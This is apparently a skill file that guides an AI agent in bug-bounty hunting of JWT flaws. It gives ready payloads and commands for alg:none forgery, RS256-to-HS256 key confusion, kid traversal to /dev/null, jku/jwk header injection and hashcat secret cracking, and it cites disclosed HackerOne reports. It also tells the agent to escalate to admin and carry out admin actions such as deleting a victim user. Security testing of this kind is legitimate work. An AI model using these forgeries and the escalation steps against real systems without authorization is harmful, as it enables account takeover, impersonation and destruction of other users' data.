---
name: hunt-jwt-crypto
description: "Hunt JWT cryptographic failures — alg:none signature-stripping and RS256→HS256 key-confusion that let an attacker forge a token for any identity (e.g. an admin) without knowing a secret. Use when the app authenticates with a JSON Web Token (an `eyJ...` Bearer token in the Authorization header, a cookie, or a login response). This skill OWNS JWT signature/crypto forgery (alg:none, key confusion, kid/jku header injection); hunt-ato covers JWT as one ATO path, hunt-auth-bypass covers SSO/SAML token trust, hunt-api-misconfig covers non-crypto JWT handling. Critical when a forged token grants access to another user's data or an admin-only endpoint."
report_count: 7
sources: hackerone_public, portswigger_research
---

# HUNT-JWT-CRYPTO — Forgeable JSON Web Tokens (A04 Cryptographic Failures)

## What actually pays

A JWT is `header.payload.signature`, each base64url. The signature is the only
thing stopping you from editing the payload (your identity/role) and replaying
it. It pays **High/Critical** when the verifier can be tricked into accepting a
token you forged — so you become another user or an admin without their secret.

Two classic, generic verifier flaws:

- **`alg:none`** — the verifier trusts the token's own `alg` header. Set
  `alg:"none"`, drop the signature, edit the payload (e.g. `role:"admin"`,
  another user's `id`/`email`). A broken verifier skips signature checking.
- **RS256 → HS256 key confusion** — the token is signed RS256 (asymmetric). The
  RSA **public** key is, by definition, public. If the verifier lets you choose
  HS256, it will use that public key as the HMAC *secret* — which you also know.
  Sign an edited payload with HS256 using the public key and it validates.

## Recon — is this app JWT-based?

```
Login/token responses containing  "token":"eyJ..."   or  Set-Cookie: token=eyJ...
Authorization: Bearer eyJ...    on authenticated requests
A JWKS / public-key endpoint:   /.well-known/jwks.json, /jwks, public-key in the JS bundle
```

Decode the header (base64url the first segment). `"alg":"RS256"` → try key
confusion. Any alg → always try `alg:none` first; it's free.

## Forging the token (never hand-encode base64 — use a JWT tool)

Use a purpose-built tool so encoding/signing is correct: **jwt_tool**
(`jwt_tool <token> -T` to tamper interactively, `-X a` for alg:none, `-X k -pk
public.pem` for key confusion), Burp's **JWT Editor** extension, or a few lines
of **PyJWT**. Each forge below is the concept plus the claim to edit. To sweep
all forgery modes at once early in recon, run `jwt_tool <token> -M at` (or `-X a`
for alg:none) and `nuclei -u <target_url> -t jwt/ -timeout 10s`.

**alg:none — become admin / another user**
```
header:    {"alg":"none","typ":"JWT"}
payload:   {"data":{"id":1,"email":"admin@target.example","role":"admin"}}
signature: (empty — keep the trailing dot:  header.payload. )
```
Some verifiers reject lowercase `none` but accept `None`/`NONE`/`nOnE` — try case variants.

**RS256 → HS256 key confusion — once you have the RSA public key**
```
1. Obtain the server's RSA public key as PEM. Sources: /jwks.json or
   /.well-known/jwks.json (convert the JWK to PEM), a public-key file in the JS
   bundle, or recover it from two captured tokens (e.g. jwt_tool / rsa_sign2n).
2. Re-sign an EDITED payload with HS256, using that PEM as the HMAC secret:
      jwt_tool <token> -X k -pk public.pem
   payload edit:  {"sub":"administrator"}   (or role:"admin" / another user's id)
```
Root cause is a verifier that does NOT pin the algorithm — it reads `alg` from
the token and picks the verification routine from it, so an RS256 verifier
happily runs HMAC when you send `alg:HS256`. Exactly this hit 8x8's `v1` API
(`connect.8x8.com`): HS256 tokens signed with the RSA public key as the HMAC
secret were accepted; the fix was pinning RS256 server-side
(https://hackerone.com/reports/3800870, $1337). Detection signal: the forged
HS256-with-public-key token returns 200 on a protected endpoint. The PEM must be
byte-exact (trailing newline, header/footer) — try both with and without the
final `\n`, since the server hashes the literal file bytes.

**kid header injection — verifier loads the HMAC key from a FILE named by `kid`**
```
header:  {"alg":"HS256","kid":"../../../../../../../dev/null"}
secret:  ""     (contents of /dev/null = empty string → sign HS256 with an empty secret)
payload: {"sub":"administrator"}
```
Traverse out of the keys directory first. `kid` can also carry SQLi / command
injection / SSRF if the key lookup hits a DB / shell / URL — same idea: `kid` is
attacker-controlled and reaches a dangerous sink.

**jku / x5u header injection (RS256) — verifier fetches the public key from a URL in the token**
```
1. Host a JWKS containing a public key you control, on a server the verifier can reach.
2. Set the token's `jku` (or `x5u`) header to that URL and sign the edited payload
   with YOUR matching private key.
3. If the verifier allowlists jku hosts, chain an open-redirect or SSRF-reachable
   path on the target's OWN domain so the fetch resolves to your JWKS.
```

**jwk header self-signed key injection (RS256) — embed an attacker-controlled public key in the token**
```
header:  {"alg":"RS256","jwk":{"kty":"RSA","n":"<your_rsa_modulus>","e":"AQAB"}}
payload: {"sub":"administrator"}
signature: (sign with your matching private key)
```
Some verifiers incorrectly trust a `jwk` (JSON Web Key) claim in the header and use it to validate the signature. Generate your own RSA keypair, embed the public key in the token header, sign with your private key, and send. Works when the verifier does not verify the key's provenance or allowlist. Fastest path: Burp JWT Editor's "Embedded JWK" attack generates the keypair and injects the `jwk` for you — it also keeps the header `kid` aligned with the embedded key's `kid`, which some verifiers require to match before they'll use the key.

**Expiry / time-based claim manipulation**
```
Remove "exp" (expiration) claim entirely — many validators skip the check if absent.
Or set "nbf" (not before) to the past and "exp" (expiration) to far future (e.g. year 2099).
Edit payload: {"sub":"administrator","nbf":1000000000,"exp":4102444800}
```
Combined with any forging technique above (alg:none, key confusion, jwk injection), this
bypasses time-based validation when the verifier does not enforce strict expiry rules.

**Cross-tenant claim injection — escalate to another tenant's data via claim swaps**
```
Identify tenant-related claims in a decoded real token: "org_id", "tenant", "account_id",
"workspace_id", "customer_id". Edit the target claim to another tenant's value.
Example: {"sub":"victim@org.com","org_id":1234} → change org_id to an admin's org (e.g. 9999).
```
This is systematic IDOR via claims — if authorization logic trusts the token claims
without checking ownership server-side, you cross into another tenant's resources.
Works especially well combined with alg:none or weak-secret attacks.

Match the `payload` shape to a REAL token from the app (decode one first) — keep
its claim names, only change identity/role. A payload the app can't parse fails
for the wrong reason and wastes the attempt.

## Offline attacks — weak HMAC secret cracking

If the token is HS256 (HMAC-based) and the secret is weak or reused from a known
password list:
```bash
# Hashcat: mode 16500 = JWT
hashcat -a 0 -m 16500 <jwt_file> rockyou.txt

# jwt_tool: built-in wordlist cracking
jwt_tool <token> -C -d wordlist.txt
```
Before rockyou, try the short list of placeholder/guessable secrets devs ship by
accident: `secret`, `changeme`, `password`, `jwt`, `jwtsecret`, the app/framework
name, and literal placeholders like `N/A`, `TODO`, `your-256-bit-secret`,
`CHANGE_THIS`. elections.k8s.io signed its auth cookies with the Flask
`SECRET_KEY` set to the string `"N/A"` — guessing it gave full session forgery
and application compromise (https://hackerone.com/reports/1387366, $250). Any
framework signing-key (Flask/Django/Rails/Express) is in scope, not just tokens
literally named "JWT". Once the secret is cracked, forge any token using HS256
with that secret (via jwt_tool or PyJWT).

## Techniques From Disclosed Reports (HackerOne)

**Signature never verified — `decode()` used where `verify()` was meant**
```
Edit ANY claim, keep the ORIGINAL header, and leave the original (now-wrong)
signature in place:
   payload: {"sub":"victim"} → {"sub":"administrator","isAdmin":true}
   signature: (leave whatever was there — do NOT clear it)
```
Distinct from `alg:none`: here the verifier decodes the token and reads claims
but never runs the signature check at all, so a token with a *garbage* signature
is accepted. Detection signal: a token whose signature you deliberately corrupted
(flip the last base64url char) still returns 200. Seen in the OIDC/ID4me handler
where user-authentication JWTs had no signature verification, giving an
authentication bypass (https://hackerone.com/reports/3489490, $2500). Test order:
(1) corrupt-signature token, (2) `alg:none`, (3) key confusion — each isolates a
different verifier bug.

**Audience / issuer claim not validated — replay a token minted for a different service**
```
Take a VALID, properly-signed token the target issued for ANOTHER audience
(a sibling service, a different API, an OIDC relying party you control), send it
as-is to the target:
   aud: "https://other-service.example"   (unchanged, real signature intact)
```
If the verifier checks only the signature and not `aud`/`iss`, a stolen or
attacker-obtained token for a different audience grants access, and the target
then honors the token's `groups`/`role` claims. This is Argo CD CVE-2023-22482:
the API accepted signed tokens without validating the audience claim, so a token
intended for a different audience granted privileges from its `groups` claim
(https://hackerone.com/reports/1889161, Critical). Detection signal: a token you
obtained from a *different* issuer/audience (same signing key or federated IdP)
authenticates on the target. Hunt for shared signing keys across a company's
microservices — one leaked/issuable token then unlocks all of them.

**Revoked / stale token still honored after the account is gone**
```
1. Capture a valid session/Access JWT for an account you control.
2. Have the account deleted, disabled, or its seat/session cleared.
3. Replay the SAME token (or reuse its preserved metadata under another still-active
   account in the same org) against the protected app.
```
If authorization trusts only the signed token and never re-checks live account
state server-side, the token keeps working past revocation. Cloudflare Zero Trust
Access allowed reaching protected SaaS apps with a deleted/disabled user by
preserving the Access JWT metadata and pairing it with another active org account
(https://hackerone.com/reports/2122690, High). Detection signal: a protected
endpoint returns 200 with a token whose backing account was deleted/disabled.
Impact: persistence after offboarding — demonstrate access with an account that
was explicitly removed.

**Excessive / irrevocable token lifetime — long-lived tokens with no revocation**
```
Decode exp. Measure (exp - iat). If it is weeks/months/years, or there is no exp,
and there is no server-side revocation list, a single captured token = durable
access. Confirm an OLD captured token still authenticates long after issue.
```
Sign in with Apple minted long-life OIDC JWTs that were effectively irrevocable,
letting a holder impersonate the user across devices without re-auth until the
validity window was shortened (https://hackerone.com/reports/1593413). Detection
signal: a token captured days/weeks ago still returns 200; logging out / changing
password does not invalidate it. Combine with any leak/theft primitive for a
long-lived ATO.

**Non-constant-time HMAC verification — remote timing side-channel on the signature**
```
Fix header+payload, vary the signature byte-by-byte, and measure response-time
differences for the first mismatching byte to recover a valid MAC character by
character (requires many timed samples; single-packet / low-jitter helps).
```
Firefly's `verify_access_token()` compared HMAC values with a byte-by-byte
compare that short-circuited at the first mismatch, a classic timing oracle on
the signature check (https://hackerone.com/reports/240958). Detection signal:
measurable, monotonic response-time increase as more leading signature bytes are
correct. Lower-likelihood over the network, but flag any custom token verifier
not using a constant-time compare (`hmac.compare_digest`, `crypto.timingSafeEqual`).

## Drive to the ADMIN objective — do not stop at a working forge

A forge that loads YOUR own `/my-account` only proves the mechanism; the objective
is **admin**. Once any forge is accepted, escalate immediately, in order:

1. Forge admin identity (payload `{"sub":"administrator"}`, matching a decoded real
   token's claim names — `sub`/`role`/`isAdmin`/`username`; e.g. an HS256 token with
   `kid` → `/dev/null` and an empty secret) and hit `GET /admin`.
2. On 200, perform the admin action with the SAME token, e.g.
   `GET /admin/delete?username=<victimuser>` (read the admin page for the exact verb).

A 401 means the claim/alg is wrong — change ONE thing (kid depth, claim name/value,
or alg) and retry `/admin`; don't drift back to `/my-account` or a token-less request.

## Proof of impact & validation

- Point the forged token at a protected/admin endpoint and prove **cross-identity
  data access**: an account/user listing (multiple users' emails), another user's
  object, or a completed admin action (the deleted-user confirmation). A 200 that
  returns only your own data, or a 401, is NOT proof.
- Decode and confirm the token you sent actually carries the edited claims.
- `alg:none` rejected (401) just means that flaw is patched — try key confusion
  before concluding the app is safe.

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques. Fetch the URL when a technique looks directly applicable to a target.

### Introducing SignSaboteur: forge signed web tokens with ease (2024)
- **What:** Burp extension that automates JWT and signed-token attacks — `alg:none`, key confusion (RS256→HS256), `kid` injection, `jku`/`x5u` redirect, blank password, HMAC key-guessing, and embedded-JWK attacks in one click
- **When to use:** any target using JWTs — load the extension, feed it every token you see; it auto-detects vulnerable configurations faster than manual testing
- **Key insight:** the tool tests 15+ attack vectors per token including edge cases like `kid` path traversal to `/dev/null` with empty secret, and `jku` pointing to attacker-controlled JWKS endpoint — covers the full attack surface beyond just `alg:none`
- URL: https://portswigger.net/research/introducing-signsaboteur-forge-signed-web-tokens-with-ease

### Three New Attacks Against JSON Web Tokens (2023)
- **What:** Three novel JWT attack primitives — (1) key recovery from two known tokens signed with the same RSA key, (2) cross-service JWT reuse via shared signing keys in microservices, (3) JWS/JWE confusion attack
- **When to use:** target uses RSA-signed JWTs — try key recovery if you have 2+ tokens; target has multiple services sharing a JWT secret — try cross-service token replay; target accepts both JWS and JWE — try confusion
- **Key insight:** if you have two RS256 JWTs signed by the same key, mathematical GCD on the signatures can recover the public key — then use it for RS256→HS256 key confusion to forge arbitrary tokens; microservices that share a signing key let you escalate from a low-priv service's token to a high-priv service
- URL: https://i.blackhat.com/BH-US-23/Presentations/US-23-Tervoort-Three-New-Attacks-Against-JSON-Web-Tokens-whitepaper.pdf

### Abusing JWT public keys without the public key (2021)
- **What:** Extract the RSA public key from two JWT signatures using mathematical GCD, then use it for RS256→HS256 key confusion
- **When to use:** target uses RSA-signed JWTs and you have at least 2 tokens but NOT the public key — don't assume you need to find `/.well-known/jwks.json`
- **Key insight:** given two RS256 JWTs from the same key, compute `jwt_forgery.py` GCD extraction → recover n and e → build the public key → sign a forged token with HS256 using the recovered public key as the HMAC secret → if the server uses the same key object for verification, the forged token is accepted
- URL: https://blog.silentsignal.eu/2021/02/08/abusing-jwt-public-keys-without-the-public-key/

### Critical Vulnerabilities in JSON Web Token Libraries (2015)
- **What:** The original alg:none and RS256→HS256 key confusion attacks — foundational JWT vulnerabilities still found in production
- **When to use:** ALWAYS test these first on any JWT target — they remain the highest-ROI JWT attacks due to library misconfigurations and legacy code
- **Key insight:** (1) change `alg` to `none` and strip the signature — many libraries accept it; (2) change `alg` from RS256 to HS256 and sign with the RSA public key as the HMAC secret — the server uses its public key (meant for RSA verification) as the HMAC secret, and the forged signature matches
- URL: https://www.chosenplaintext.ca/2015/03/31/jwt-algorithm-confusion.html

### Magic Hashes (2015, #9)
- **What:** PHP loose comparison (`==`) with MD5/SHA1 hashes starting with `0e` are interpreted as scientific notation (zero) — any two "magic" hashes compare as equal
- **When to use:** target runs PHP and uses `==` for hash comparison (password resets, token validation, HMAC verification) — common in legacy PHP apps
- **Key insight:** `md5('240610708')` = `0e462097431906509019562988736854` — PHP `==` treats this as `0^462...` = 0; find another input whose hash also starts `0e[0-9]+` and the comparison returns true; applies to password reset tokens, API signatures, any PHP `==` on hashes
- URL: https://www.whitehatsec.com/blog/magic-hashes/
